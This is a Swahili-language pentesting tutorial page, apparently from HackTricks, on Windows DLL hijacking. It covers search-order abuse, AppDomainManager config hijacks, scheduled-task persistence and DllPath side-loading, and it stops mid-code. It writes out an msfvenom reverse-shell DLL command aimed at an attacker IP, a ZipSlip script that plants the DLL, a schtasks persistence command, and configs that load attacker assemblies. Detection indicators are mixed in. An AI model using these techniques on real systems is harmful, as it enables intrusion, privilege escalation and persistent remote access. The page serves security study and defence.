# <span class="translation-source-anchor" id="dll-hijacking"></span>Utekaji wa DLL

{{#include ../../../banners/hacktricks-training.md}}


## <span class="translation-source-anchor" id="basic-information"></span>Taarifa za Msingi

Utekaji wa DLL unahusisha kushawishi programu inayoaminika kupakia DLL hasidi. Neno hili linajumuisha mbinu kadhaa kama vile **Ughushi wa DLL, Uingizaji na Upakiaji wa Pembeni**. Hutumika hasa kutekeleza msimbo na kudumisha uwepo, na mara chache zaidi, kuongeza mapendeleo. Ingawa hapa mkazo ni kuongeza mapendeleo, mbinu ya utekaji hubaki ileile bila kujali lengo.

### <span class="translation-source-anchor" id="common-techniques"></span>Mbinu za Kawaida

Mbinu kadhaa hutumika kuteka DLL, na ufanisi wa kila moja hutegemea jinsi programu inavyopakia DLL:<sup>[[4]](#references)</sup>

1. **Ubadilishaji wa DLL**: Kubadilisha DLL halisi na DLL hasidi, na ikiwezekana kutumia Uwakilishi wa DLL ili kuhifadhi utendaji wa DLL asilia.
2. **Utekaji wa Mpangilio wa Utafutaji wa DLL**: Kuweka DLL hasidi kwenye njia ya utafutaji iliyo mbele ya ile halali, kwa kutumia vibaya mpangilio wa utafutaji wa programu.
3. **Utekaji wa DLL Isiyokuwepo**: Kuunda DLL hasidi ili programu ipakie, ikidhani kuwa ni DLL inayohitajika lakini haipo.
4. **Uelekezaji Upya wa DLL**: Kurekebisha vigezo vya utafutaji kama vile `%PATH%` au faili za `.exe.manifest` / `.exe.local` ili kuelekeza programu kwenye DLL hasidi.
5. **Ubadilishaji wa DLL ya WinSxS**: Kubadilisha DLL halali na inayolingana nayo hasidi katika saraka ya WinSxS; mbinu hii mara nyingi huhusishwa na upakiaji wa DLL wa pembeni.
6. **Utekaji wa DLL kupitia Njia Husiani**: Kuweka DLL hasidi kwenye saraka inayodhibitiwa na mtumiaji pamoja na programu iliyonakiliwa, kwa namna inayofanana na mbinu za Utekelezaji kupitia Mwakilishi wa Baina.

Programu inaweza pia kuwa na **kipakiaji chake cha DLL**. Mchakato wenye mapendeleo unaweza kuorodhesha saraka ndogo kama vile `Libraries` au `Plugins` na kupitisha DLL iliyochaguliwa kwa programu saidizi, bila kutegemea mpangilio wa kawaida wa utafutaji wa DLL wa Windows. Ikiwa akaunti nyingine inaweza kuunda faili katika saraka hiyo mahususi, ichukulie kama kidokezo cha uchunguzi: thibitisha utambulisho wa mchakato, ACL inayotumika ya saraka, kanuni ya kuchagua faili na operesheni ya upakiaji inayoweza kufikiwa. Saraka inayoweza kuandikwa iliyo karibu na faili inayotekelezeka haithibitishi kwamba mchakato hupakia DLL kutoka humo.

{{#ref}}
windows-cpython-build-landmark-sys-path-hijacking.md
{{#endref}}

### <span class="translation-source-anchor" id="post-installation-pe-import-grafting"></span>Uunganishaji wa uingizaji wa PE baada ya usakinishaji

Upakiaji wa kawaida wa pembeni huacha PE inayoaminika bila mabadiliko na hushinda utatuzi wa majina ya DLL. **Uunganishaji wa uingizaji** badala yake hurekebisha PE ambayo tayari imepakiwa na programu inayoaminika. Mshambulizi huongeza kifafanuzi cha uingizaji na maingizo yanayohusiana ya utafutaji/IAT kwa DLL inayodhibitiwa na mshambulizi. Windows inapotatua utegemezi huo kwa kujirudia, hupanga DLL iliyoongezwa kwenye kumbukumbu na kuendesha msimbo wake wa uanzishaji ndani ya mchakato ambao vinginevyo ni halali. Huu ni urekebishaji wa PE iliyo kwenye diski, si operesheni sawa na kubadilisha kielekezi cha kitendakazi cha IAT kilicho hai kwa ndoano ya wakati wa utekelezaji.<sup>[[31]](#references)[[32]](#references)</sup>

PE iliyorekebishwa inaweza kuwa DLL ya kati ya mtengenezaji badala ya faili inayotekelezeka iliyoanzishwa na mtumiaji au Kipanga Kazi. Mlolongo unaoweza kutumika tena ni:<sup>[[32]](#references)</sup>

1. Nakili faili inayotekelezeka halali na vitegemezi vyake kwenye saraka inayodhibitiwa na mshambulizi.
2. Rekebisha miundo ya uingizaji ya tegemezi moja ili irejelee DLL hasidi, huku ukihifadhi exports zinazotarajiwa na tabia ya kawaida ya tegemezi hiyo.
3. Sanidi autorun au kazi iliyoratibiwa ili iwashe kitekelezaji halali. Kipakiaji hupanga tegemezi lililobadilishwa kwenye kumbukumbu, kisha DLL iliyoingizwa hivi karibuni. Tazama [Kuongezeka kwa Haki kwa kutumia Autoruns](../privilege-escalation-with-autorun-binaries.md#scheduled-tasks) kwa uorodheshaji wa kazi.
4. Epuka kazi nzito ndani ya `DllMain`; kipakiaji kilichozingatiwa kiliunda uzi wa mfanyakazi na kuendelea na usimbuaji fiche wa hatua kwa hatua humo.

Hii ni tofauti na udukuzi wa mnyororo wa ugavi upande wa muuzaji wakati kifurushi cha muuzaji kiko safi na urekebishaji wa uingizaji unafanywa baada ya usakinishaji. Chunguza kila moduli katika saraka ya hatua kwa hatua, si EXE mwenyeji pekee: linganisha orodha za uingizaji na heshi za vitegemezi na usakinishaji unaojulikana kuwa salama, thibitisha sahihi, na chunguza jozi za programu za muuzaji zinazozinduliwa kutoka maeneo yasiyo ya kawaida yanayoweza kuandikwa, kama vile `C:\ProgramData`. Kazi iliyoratibiwa inayoelekeza kwenye ripota ya hitilafu au kisasishaji kilichonakiliwa katika saraka kama hiyo ni sehemu muhimu sana ya kufuatilia.<sup>[[32]](#references)</sup>


### <span class="translation-source-anchor" id="appdomainmanager-hijacking-execonfig--attacker-assembly"></span>Utekaji wa AppDomainManager (`<exe>.config` + programu-jalizi ya mshambuliaji)

Upakiaji wa DLL wa pembeni wa kawaida si njia pekee ya kufanya mchakato unaoaminika wa **.NET Framework** upakie msimbo wa mshambuliaji. Ikiwa kitekelezaji lengwa ni programu ya **managed** , CLR pia hukagua **faili ya usanidi wa programu** iliyopewa jina la kitekelezaji (kwa mfano `Setup.exe.config`). Faili hiyo inaweza kufafanua **AppDomainManager** maalum. Ikiwa usanidi unaelekeza kwenye programu-jalizi inayodhibitiwa na mshambuliaji iliyowekwa karibu na EXE, CLR huipakia **kabla ya njia ya kawaida ya msimbo wa programu** na kuiendesha ndani ya mchakato unaoaminika.<sup>[[24]](#references)</sup>

Kulingana na schema ya usanidi wa .NET Framework ya Microsoft, `<appDomainManagerAssembly>` na `<appDomainManagerType>` zote lazima ziwepo ili meneja maalum atumike.<sup>[[16]](#references)[[17]](#references)</sup>

Usanidi wa chini kabisa:

```xml
<configuration>
  <runtime>
    <appDomainManagerAssembly value="EvilMgr, Version=1.0.0.0, Culture=neutral, PublicKeyToken=null" />
    <appDomainManagerType value="EvilMgr.Loader" />
  </runtime>
</configuration>
```

Meneja wa chini kabisa:

```csharp
using System; using System.Runtime.InteropServices;
public sealed class Loader : AppDomainManager {
  [DllImport("user32.dll")] static extern int MessageBox(IntPtr h, string t, string c, int m);
  public override void InitializeNewDomain(AppDomainSetup appDomainInfo) {
    MessageBox(IntPtr.Zero, "Loaded inside trusted .NET host", "AppDomain hijack", 0);
  }
}
```

Maelezo ya kiutendaji:
- Huu ni ufundi mahususi wa **.NET Framework** . Unategemea uchanganuzi wa usanidi wa CLR, si mpangilio wa utafutaji wa DLL wa Win32.
- Mwenyeji lazima awe **EXE iliyosimamiwa** kweli. Ukaguzi wa haraka: `sigcheck -m target.exe`, `corflags target.exe`, au tafuta **Kichwa cha CLR Runtime** katika metadata ya PE.
- Jina la faili ya usanidi lazima lilingane kabisa na jina la kitekelezaji (`<binary>.config`) na kwa kawaida huwa **karibu na EXE**.
- Hii ni muhimu kwa **jozi za programu zilizotiwa sahihi za Microsoft/muuzaji** kwa sababu EXE inayoaminika hubaki bila kuguswa huku programu-jalizi hasidi inayosimamiwa ikitekelezwa ndani ya mchakato.
- Ikiwa tayari una saraka ya kisakinishi/kisasishaji inayoweza kuandikwa, utekaji wa AppDomainManager unaweza kutumika kama **hatua ya kwanza**, ikifuatiwa na upakiaji wa DLL wa pembeni wa kawaida au upakiaji wa kuakisi kwa hatua za baadaye.

### <span class="translation-source-anchor" id="signed-appdomainmanager-type-as-a-configuration-file-gadget"></span>Aina ya AppDomainManager iliyotiwa sahihi kama kifaa cha faili ya usanidi

Utekaji wa kawaida wa usanidi wa AppDomainManager ulioelezwa hapo juu huelekeza kwenye programu-jalizi ya mshambuliaji. Njia tofauti ya .NET Framework hutumia **programu-jalizi iliyotiwa sahihi**, iliyowekwa pamoja na mwenyeji au inayoweza kutatuliwa kwa njia nyingine, ambayo aina yake ya meneja husoma data saidizi inayodhibitiwa na mshambuliaji. Mshambuliaji bado anahitaji kudhibiti `.exe.config` iliyo karibu na mwenyeji unaosimamiwa na faili saidizi; sahihi kwenye programu-jalizi iliyochaguliwa haifanyi ingizo lake la usanidi kuwa salama. Utaratibu wa usanidi ni tabia iliyothibitishwa ya AppDomainManager, ilhali mnyororo wa aina iliyotiwa sahihi ulio hapa chini ulionekana katika uchanganuzi wa NetamLoader.<sup>[[16]](#references)[[17]](#references)[[35]](#references)</sup>

Katika mnyororo huo, usanidi huchagua `Microsoft.ApplicationServer.Caching.DataCacheFactoryConfiguration` kutoka kwa `Microsoft.HostIntegration.Connectors`. Wakati wa uanzishaji, hutafuta `fabric.config` katika saraka ya programu. Ingizo la `customType` hutaja `System.Resources.ResXResourceSet` na kutoa `Resources.resx` kama hoja ya kijenzi chake, na hivyo kufikia kichanganuzi cha rasilimali bila kuambatisha DLL ya msimamizi iliyoundwa na mshambuliaji. Hili linahitaji assembly iliyotiwa saini inayohusiana na AppFabric pamoja na madarasa ya mfumo yaliyotajwa yaweze kutatuliwa kwenye lengwa; si sifa ya jumla ya EXE yoyote inayodhibitiwa.<sup>[[35]](#references)</sup> AppDomainManager iliyosanidiwa pia huhitaji programu yenye uaminifu kamili; vinginevyo CLR hutupa `TypeLoadException`.<sup>[[16]](#references)[[17]](#references)</sup>

```xml
<!-- in <host>.exe.config -->
<configuration>
  <runtime>
    <appDomainManagerType value="Microsoft.ApplicationServer.Caching.DataCacheFactoryConfiguration" />
    <appDomainManagerAssembly value="Microsoft.HostIntegration.Connectors, Version=1.0.0.0, Culture=neutral, PublicKeyToken=31bf3856ad364e35" />
  </runtime>
</configuration>
```

```xml
<!-- adjacent fabric.config -->
<section name="foo">
  <customType className="System.Resources.ResXResourceSet, System.Windows.Forms, Version=4.0.0.0, Culture=neutral, PublicKeyToken=b77a5c561934e089(Resources.resx)" />
</section>
```

Maudhui ya `Resources.resx` ndiyo sehemu ya kupokea deserialization, si faili ya data tu; tazama [RESX hadi BinaryFormatter na XAML](../../../pentesting-web/deserialization/basic-.net-deserialization-objectdataprovider-gadgets-expandedwrapper-and-json.net.md#resx-resource-parsing-to-binaryformatter-and-xaml). Katika hatua iliyoripotiwa, kipakiaji cha XAML pia kilipata ufunguo wake wa AES kutoka kwenye heshi ya SHA-256 ya **mstari kamili wa amri wa mwenyeji uliobadilishwa kuwa herufi ndogo** na kutumia baiti 16 za kwanza za blob iliyosimbuliwa kama IV yake. Kwa hiyo, kucheza tena faili kwa kutumia mstari tofauti wa amri husababisha usimbuaji kushindwa kabla ya XAML inayofuata kupakiwa.<sup>[[35]](#references)</sup>

### <span class="translation-source-anchor" id="appdomainmanager-as-a-downloader--scheduled-task-bootstrap"></span>AppDomainManager kama kipakuaji + kianzilishi cha kazi iliyoratibiwa

Mchoro wa kawaida wa uvamizi ni kuoanisha EXE inayoaminika inayodhibitiwa na faili hasidi ya `*.config` pamoja na DLL hasidi ya AppDomainManager inayofanya kazi tu kama **kianzilishi kidogo**:<sup>[[25]](#references)</sup>

1. Mtumiaji huzindua kisakinishi au kisasishaji cha .NET kilichotiwa saini kutoka eneo linaloaminika, kama vile `%USERPROFILE%\Downloads`.
2. Faili ya usanidi iliyo karibu nayo husababisha CLR kupakia assembly ya mshambuliaji **kabla** ya mantiki halali ya programu kuanza.
3. Msimamizi hasidi hutekeleza **kizuizi cha njia** (kwa mfano, kuendelea tu ikiwa EXE mwenyeji inaendeshwa kutoka `Downloads`, na kuruhusu hatua ya pili iendeshwe kutoka `%LOCALAPPDATA%` pekee).
4. Ukaguzi ukifaulu, hupakua payload halisi kwenye njia inayoweza kuandikwa na mtumiaji kama vile `%LOCALAPPDATA%\PerfWatson2.exe` na kusakinisha udumishaji kwa kutumia kazi iliyoratibiwa.

Kwa nini toleo hili ni muhimu:
- EXE mwenyeji iliyotiwa saini hubaki bila kubadilishwa, kwa hiyo uchunguzi wa awali unaokagua heshi ya faili kuu ya binary pekee unaweza kukosa uvamizi huo.
- **Uchambuzi dhidi ya njia** rahisi ni wa kawaida: kuhamisha jozi ya ZIP/EXE/DLL hadi Desktop, Temp, au njia ya sandbox kunaweza kuvunja mnyororo kimakusudi.
- DLL ya AppDomainManager ya hatua ya kwanza inaweza kubaki ndogo na isiyoonekana sana huku programu hasidi halisi ikipakuliwa baadaye.

Mfano mdogo wa udumishaji unaoonekana mara nyingi pamoja na mchoro huu:

```cmd
schtasks /create /tn "GoogleUpdaterTaskSystem140.0.7272.0" /sc onlogon /tr "%LOCALAPPDATA%\PerfWatson2.exe" /rl highest /f
```

Notes:
- ` /rl highest` humaanisha **kiwango cha juu zaidi kinachopatikana** kwa mtumiaji/kikao hicho; peke yake haihakikishi kupandishwa hadi SYSTEM.
- Mbinu hii mara nyingi huainishwa vyema zaidi kama **utekelezaji/udumishaji kupitia matumizi mabaya ya usanidi wa .NET** kuliko utekaji wa kawaida wa mpangilio wa utafutaji wa DLL inayokosekana, ingawa waendeshaji mara nyingi huunganisha mbinu zote mbili.

Viashiria vya ugunduzi:
- Faili zinazotekelezeka za .NET zilizotiwa saini zinazozinduliwa kutoka **njia za kutoa ZIP**, `Downloads`, `%TEMP%`, au folda nyingine zinazoweza kuandikwa na mtumiaji, zikiwa na `<exe>.config` iliyo **pamoja katika eneo hilo hilo** .
- Kazi mpya zilizopangwa ambazo kitendo chake kinaelekeza kwenye `%LOCALAPPDATA%`, `%APPDATA%`, au `Downloads` na ambazo majina yake yanaiga visasishi vya vivinjari/wauzaji.
- Michakato ya bootstrap inayosimamiwa na ya muda mfupi ambayo hupakua EXE nyingine mara moja, kisha kuwasha `schtasks.exe`.
- Sampuli zinazokatiza utekelezaji mapema isipokuwa njia ya faili inayotekelezeka ilingane na saraka inayotarajiwa ya wasifu wa mtumiaji.

### <span class="translation-source-anchor" id="hijacking-an-existing-scheduled-task-to-relaunch-the-sideload-chain"></span>Kutekeleza utekaji wa kazi iliyopangwa iliyopo ili kuwasha tena mnyororo wa upakiaji wa kando

Kwa ajili ya kudumu, usitafute tu **kuunda kazi mpya**. Baadhi ya makundi ya wavamizi husubiri hadi kisakinishi halali kiunde **kazi ya kawaida ya kusasisha** , kisha **hubadilisha kitendo cha kazi** ili jina, mwandishi na kichochezi vilivyopo viendelee kuonekana vya kawaida kwa watetezi.

Mtiririko wa kazi unaoweza kutumika tena:
1. Sakinisha/endesha programu halali na utambue kazi ambayo kwa kawaida huunda.
2. Hamisha XML ya kazi na uandike thamani za sasa za `<Exec><Command>` / `<Arguments>`.<sup>[[23]](#references)</sup>
3. Badilisha kitendo pekee ili kazi iwashe **EXE mwenyeji unayemwamini** kutoka kwenye saraka ya uwekaji ya muda inayoweza kuandikika na mtumiaji, ambayo kisha hupakia kando au kupitia AppDomain mzigo halisi.
4. Sajili upya jina lilelile la kazi badala ya kuunda kifaa kipya cha kudumu kinachoonekana wazi.

```cmd
schtasks /query /tn "<TaskName>" /xml > task.xml
:: edit the <Exec><Command> and optional <Arguments> nodes
schtasks /create /tn "<TaskName>" /xml task.xml /f
```

Kwa nini ni vigumu zaidi kugundua:
- Jina la kazi bado linaweza kuonekana halali (kwa mfano, kisasishe cha muuzaji).
- Huduma ya **Task Scheduler** huiwasha, kwa hivyo uthibitishaji wa mchakato mzazi/mababu mara nyingi huona mnyororo wa upangaji unaotarajiwa badala ya `explorer.exe`.
- Timu za DFIR zinazotafuta tu **majina mapya ya kazi** zinaweza kukosa kazi ambayo usajili wake tayari ulikuwepo lakini kitendo chake sasa kinaelekeza kwenye `%LOCALAPPDATA%`, `%APPDATA%`, au njia nyingine inayodhibitiwa na mshambuliaji.

Mikakati ya haraka ya uchunguzi:
- `schtasks /query /fo LIST /v | findstr /i "TaskName Task To Run"`
- `Get-ScheduledTask | % { [pscustomobject]@{TaskName=$_.TaskName; TaskPath=$_.TaskPath; Exec=($_.Actions | % Execute)} }`
- Linganisha XML ya `C:\Windows\System32\Tasks\*` na metadata ya `HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Schedule\TaskCache\Tree\*` dhidi ya msingi wa kawaida.
- Toa tahadhari kazi ya **kusasisha inayoonekana ya muuzaji** inapotekelezwa kutoka **saraka zinazoweza kuandikika na mtumiaji** au inapowasha EXE ya .NET yenye faili ya `*.config` iliyo pamoja nayo.

> [!TIP]
> Kwa mnyororo wa hatua kwa hatua unaounganisha uwekaji wa HTML, usanidi wa AES-CTR na vipandikizi vya .NET juu ya upakiaji wa DLL wa kando, kagua mtiririko wa kazi hapa chini.

{{#ref}}
advanced-html-staged-dll-sideloading.md
{{#endref}}

### <span class="translation-source-anchor" id="binding-a-side-loaded-stage-to-the-service-command-line"></span>Kufungamanisha hatua iliyopakiwa kando na mstari wa amri wa huduma

DLL iliyopakiwa kando inaweza kuhitaji zaidi ya EXE mwenyeji na jina la DLL linalotarajiwa. Mandiant ilieleza kipakiaji kinachofungamanisha usimbuaji wa mzigo na hoja ya mstari wa amri pamoja na jina la faili inayotekelezeka ya mwenyeji.<sup>[[33]](#references)</sup> Katika mnyororo wa baadaye uliotegemea huduma, mwenyeji halali aliyenakiliwa alipakia `mscoree.dll` iliyokuwa jirani, ambayo ilitoa `LockClrVersion` na kusimbua hatua yake iliyopachikwa baada tu ya kupata ufunguo wa AES-128 kutoka kwenye hoja ya huduma na jina la msingi la faili inayotekelezeka ya mwenyeji. Kila ingizo lilifupishwa au kujazwa NUL hadi baiti 16; ufunguo wa baiti kwa baiti ulikuwa `argument XOR embedded_key XOR executable_basename`, kisha mzigo ulisimbuliwa kwa AES-CBC bila kujaza. Kubadilisha jina la mwenyeji au kumzindua bila hoja inayotarajiwa hubadilisha ufunguo na kuzuia hatua hii kusimbuliwa, hata kama DLL bado inapakiwa. Hifadhi hoja ya mstari wa amri na jina la msingi kama zilivyo wakati wa kunakili au kuchanganua lahaja hii.<sup>[[34]](#references)</sup>

Hii ni **kizuizi cha upakiaji kilichowekwa juu ya upakiaji wa pembeni wa DLL wa kawaida**, si kanuni mpya ya mpangilio wa utafutaji wa DLL wala mbinu ya kuongeza haki za ufikiaji yenyewe. Muktadha wa usalama wa huduma ndio huamua kiwango cha haki za ufikiaji kitakachopatikana. [Mtiririko wa kazi wa C2 wa GitHub issue/file](../../../generic-methodologies-and-resources/github-issues-and-repository-files-c2.md) unaeleza usafirishaji wa baadaye kando.<sup>[[34]](#references)</sup>

## <span class="translation-source-anchor" id="finding-missing-dlls"></span>Kutafuta DLL zinazokosekana

Njia inayotumika zaidi ya kupata DLL zinazokosekana kwenye mfumo ni kuendesha [procmon](https://docs.microsoft.com/en-us/sysinternals/downloads/procmon) kutoka sysinternals, **ukiweka** **vichujio 2 vifuatavyo**:

![Mbinu za Kawaida - Kutafuta DLL zinazokosekana: Njia inayotumika zaidi ya kupata DLL zinazokosekana kwenye mfumo ni kuendesha procmon kutoka sysinternals, ukiweka vichujio 2 vifuatavyo](<../../../images/image (961).png>)

![Mbinu za Kawaida - Kutafuta DLL zinazokosekana: Njia inayotumika zaidi ya kupata DLL zinazokosekana kwenye mfumo ni kuendesha procmon kutoka sysinternals, ukiweka vichujio 2 vifuatavyo](<../../../images/image (230).png>)

na uonyeshe tu **Shughuli za Mfumo wa Faili**:

![Mbinu za Kawaida - Kutafuta DLL zinazokosekana: na uonyeshe tu Shughuli za Mfumo wa Faili](<../../../images/image (153).png>)

Ikiwa unatafuta **DLL zinazokosekana kwa ujumla** , **iache** ikiendelea kwa **sekunde** kadhaa.\
Ikiwa unatafuta **DLL inayokosekana ndani ya programu tekelezi mahususi**, weka kichujio kingine kama vile **"Process Name" "contains" `<exec name>`**, kiendeshe, kisha usimamishe kunasa matukio.<sup>[[9]](#references)</sup>

## <span class="translation-source-anchor" id="exploiting-missing-dlls"></span>Kutumia Vibaya DLL Zinazokosekana

Ili kuongeza haki za ufikiaji, tafuta **DLL ambayo mchakato wenye haki za juu hujaribu kuipakia** kutoka eneo unaloweza kuandikia. Hili linaweza kutokea unapodhibiti saraka inayotafutwa kabla ya saraka iliyo na DLL halisi, au wakati DLL iliyoombwa haipo na unaweza kuandika kwenye mojawapo ya saraka zinazotafutwa.

### <span class="translation-source-anchor" id="dll-search-order"></span>Mpangilio wa Utafutaji wa DLL

**Katika** [**nyaraka za Microsoft**](https://docs.microsoft.com/en-us/windows/win32/dlls/dynamic-link-library-search-order#factors-that-affect-searching) **unaweza kupata maelezo mahususi kuhusu jinsi DLL zinavyopakiwa.**

**Programu za Windows** hutafuta DLL kwa kufuata seti ya **njia za utafutaji zilizobainishwa mapema**, kwa kufuata mpangilio maalumu. Tatizo la utekaji wa DLL hutokea wakati DLL hasidi inapowekwa kimkakati kwenye mojawapo ya saraka hizi, na hivyo kuhakikisha inapakiwa kabla ya DLL halisi. Suluhisho la kuzuia hili ni kuhakikisha programu inatumia njia kamili zinaporejelea DLL inazohitaji.

Unaweza kuona **mpangilio wa utafutaji wa DLL kwenye mifumo ya biti 32** hapa chini:

1. Saraka ambayo programu ilipakiwa kutoka humo.
2. Saraka ya mfumo. Tumia chaguo za kukokotoa la [**GetSystemDirectory**](https://docs.microsoft.com/en-us/windows/desktop/api/sysinfoapi/nf-sysinfoapi-getsystemdirectorya) kupata njia ya saraka hii.(_C:\Windows\System32_)
3. Saraka ya mfumo ya biti 16. Hakuna chaguo za kukokotoa linalopata njia ya saraka hii, lakini hutafutwa. (_C:\Windows\System_)
4. Saraka ya Windows. Tumia chaguo za kukokotoa la [**GetWindowsDirectory**](https://docs.microsoft.com/en-us/windows/desktop/api/sysinfoapi/nf-sysinfoapi-getwindowsdirectorya) kupata njia ya saraka hii.
   1. (_C:\Windows_)
5. Saraka ya sasa.
6. Saraka zilizoorodheshwa katika kigezo cha mazingira cha PATH. Kumbuka kuwa hii haijumuishi njia ya kila programu iliyoainishwa na ufunguo wa usajili wa **App Paths** . Ufunguo wa **App Paths** hautumiki wakati wa kukokotoa njia ya utafutaji ya DLL.

Huo ndio mpangilio wa **chaguo-msingi** wa utafutaji huku **SafeDllSearchMode** ikiwa imewashwa. Inapozimwa, saraka ya sasa hupanda hadi nafasi ya pili. Ili kuzima kipengele hiki, unda thamani ya usajili ya **HKEY_LOCAL_MACHINE\System\CurrentControlSet\Control\Session Manager**\\**SafeDllSearchMode** na uiweke kuwa 0 (chaguo-msingi ni kuwashwa).

Ikiwa chaguo la kukokotoa la [**LoadLibraryEx**](https://docs.microsoft.com/en-us/windows/desktop/api/LibLoaderAPI/nf-libloaderapi-loadlibraryexa) litaitwa pamoja na **LOAD_WITH_ALTERED_SEARCH_PATH** , utafutaji huanza katika saraka ya moduli inayotekelezeka ambayo **LoadLibraryEx** inapakia.

Hatimaye, DLL inaweza kupakiwa kwa kutumia njia kamili badala ya jina. Katika hali hiyo, Windows hutafuta DLL yenyewe katika njia hiyo pekee; vitegemezi vinavyoombwa kwa majina bado hufuata mpangilio unaotumika wa utafutaji.

Kuna njia nyingine za kubadilisha mpangilio wa utafutaji, lakini sitazieleza hapa.

### <span class="translation-source-anchor" id="chaining-an-arbitrary-file-write-into-a-missing-dll-hijack"></span>Kuunganisha uandishi holela wa faili na utekaji wa DLL inayokosekana

**Mbinu inayohusiana:** [kubadilisha sehemu ya kupachika kwa kutumia mount point iliyodhibitiwa na oplock dhidi ya urekebishaji wa upendeleo wa juu](../kernel-race-condition-object-manager-slowdown.md#applied-chain-oplock-gated-mount-point-switch-against-privileged-remediation).

1. Tumia vichujio vya **ProcMon** (`Process Name` = EXE lengwa, `Path` inaishia kwa `.dll`, `Result` = `NAME NOT FOUND`) kukusanya majina ya DLL ambazo mchakato unajaribu kupata lakini hauwezi.<sup>[[14]](#references)</sup>
2. Ikiwa programu ya mfumo huo inaendeshwa kwa **ratiba/huduma**, kuweka DLL yenye mojawapo ya majina hayo kwenye **saraka ya programu** (nafasi ya 1 katika mpangilio wa utafutaji) kutasababisha ipakuliwe wakati wa utekelezaji unaofuata. Katika kisa kimoja cha kichanganuzi cha .NET, mchakato ulitafuta `hostfxr.dll` katika `C:\samples\app\` kabla ya kupakia nakala halisi kutoka `C:\Program Files\dotnet\fxr\...`.
3. Tengeneza DLL ya mzigo (kwa mfano, reverse shell) yenye export yoyote: `msfvenom -p windows/x64/shell_reverse_tcp LHOST=<attacker_ip> LPORT=443 -f dll -o hostfxr.dll`.
4. Ikiwa mbinu yako ni **uandishi holela wa faili wa mtindo wa ZipSlip**, tengeneza ZIP yenye ingizo linalotoka nje ya saraka ya uchimbuaji ili DLL iishie kwenye folda ya programu:

```python
import zipfile
with zipfile.ZipFile("slip-shell.zip", "w") as z:
    z.writestr("../app/hostfxr.dll", open("hostfxr.dll","rb").read())
```

5. Wasilisha jalada kwenye kisanduku pokezi/kushiriki kinachofuatiliwa; kazi iliyoratibiwa itakapoanzisha tena mchakato, utapakia DLL hasidi na kutekeleza msimbo wako kama akaunti ya huduma.

### <span class="translation-source-anchor" id="configuration-driven-placement-into-a-dll-side-load-directory"></span>Uwekaji unaoendeshwa na usanidi kwenye saraka ya DLL ya upakiaji wa pembeni

**Usanidi wa vipengee** unaopakuliwa kwa mbali, si manifesti ya masasisho ya programu inayotekelezeka pekee, unaweza kubainisha mahali ambapo mteja huhifadhi faili zilizopakuliwa. Katika matoleo yaliyoathirika ya Windows Sogou Input Method kabla ya 16.10, `SGTool.exe --appid=scdreg -update` ilipakua usanidi wa ikoni za kamusi zenye chapa kupitia HTTP. Jibu lilitumia AES-256-CBC yenye ufunguo na IV zilizopachikwa ndani ya `SGTool.exe`, kwa hiyo usimbaji fiche haukuthibitisha seva. Mshambuliaji aliyedhibiti utatuzi wa DNS au jibu la HTTP angeweza kutoa usanidi mbadala uliosimbwa kwa njia fiche. URL za upakuaji, thamani zinazolingana za `md5`, na sehemu lengwa za `icon` zingeweza kubadilishwa kwa pamoja; jumla ya ukaguzi ilithibitisha faili zilizochaguliwa na mshambuliaji badala ya asili yake kwa muuzaji.<sup>[[36]](#references)</sup>

Fuatilia **sehemu ya usanidi → faili iliyohifadhiwa → kichochezi cha utekelezaji**. Katika kisa hiki, maingizo ya ikoni yaliyoghushiwa yalihifadhi programu inayotekelezeka iliyotiwa sahihi kama `\SogouInput\Components\SogouComMgr.exe` na DLL kama `\SogouInput\Components\libcef.dll`. Usakinishaji au upakiaji wa baadaye wa kijenzi ulizindua kidhibiti kilichobadilishwa, ambacho kilipakia DLL iliyo karibu. Vinginevyo, kidhibiti halali kingeweza kuzindua programu saidizi iliyowekwa katika saraka yenye matoleo `\Components\biz_center\<version_number>\` wakati wa kushughulikia `-invoke BizCenterComBundle BizCenterCom`; kisha programu hiyo saidizi ikapakia DLL ya jirani kwa njia ya side-loading. Njia hizi haziwezi kutumiwa kwa wakati mmoja: ya kwanza hubadilisha kidhibiti kinachohitajika na ya pili. Zote zinaweza kutatiza programu, na toleo jipya la kijenzi linaweza kukwepa saraka ya toleo iliyowekwa. Utekelezaji hufanyika katika muktadha wa kijenzi, si kwa kuwa na mapendeleo yaliyoinuliwa moja kwa moja. Kwa maelezo kuhusu mpaka unaohusiana wa metadata/checksum usiohitaji uthibitishaji, tazama [utekaji wa kisasishaji otomatiki](../abusing-auto-updaters-and-ipc.md#2-hijacking-the-update-channel-to-run-code-as-system).<sup>[[36]](#references)</sup>

### <span class="translation-source-anchor" id="forcing-sideloading-via-rtl_user_process_parametersdllpath"></span>Kulazimisha upakiaji wa DLL kwa njia ya side-loading kupitia RTL_USER_PROCESS_PARAMETERS.DllPath

Njia ya kina ya kuathiri kwa uhakika njia ya utafutaji wa DLL ya mchakato mpya ni kuweka sehemu ya DllPath katika RTL_USER_PROCESS_PARAMETERS unapounda mchakato huo kwa kutumia API asilia za ntdll. Kwa kuweka hapa saraka inayodhibitiwa na mshambulizi, mchakato lengwa unaotafuta DLL iliyoingizwa kwa jina (bila njia kamili na bila kutumia bendera salama za upakiaji) unaweza kulazimishwa kupakia DLL hasidi kutoka kwenye saraka hiyo.

Wazo kuu
- Unda vigezo vya mchakato kwa RtlCreateProcessParametersEx na uweke DllPath maalum inayoelekeza kwenye folda unayodhibiti (kwa mfano, saraka ilipo dropper/unpacker yako).
- Unda mchakato kwa RtlCreateUserProcess. Baina ya faili ya programu lengwa inapotafuta DLL kwa jina, kipakiaji kitatumia DllPath hii iliyotolewa wakati wa utatuzi, na hivyo kuwezesha side-loading ya kuaminika hata kama DLL hasidi haipo kwenye saraka moja na EXE lengwa.

Notes/limitations
- Hili huathiri mchakato wa mtoto unaoundwa; ni tofauti na SetDllDirectory, ambayo huathiri mchakato wa sasa pekee.
- Lengo lazima liingize au lipakie DLL kwa LoadLibrary kwa jina (bila njia kamili na lisilotumia LOAD_LIBRARY_SEARCH_SYSTEM32/SetDefaultDllDirectories).
- KnownDLLs na njia kamili zilizowekwa moja kwa moja kwenye msimbo haziwezi kutekwa. Exports zilizopitishwa na SxS zinaweza kubadilisha mpangilio wa kipaumbele.

Mfano mdogo wa C (ntdll, mifuatano mipana, ushughulikiaji rahisi wa hitilafu):

<details>
<summary>Mfano kamili wa C: kulazimisha side-loading ya DLL kupitia RTL_USER_PROCESS_PARAMETERS.DllPath</summary>

```c
#include <windows.h>
#include <winternl.h>
#pragma comment(lib, "ntdll.lib")

// Prototype (not in winternl.h in older SDKs)
typedef NTSTATUS (NTAPI *RtlCreateProcessParametersEx_t)(
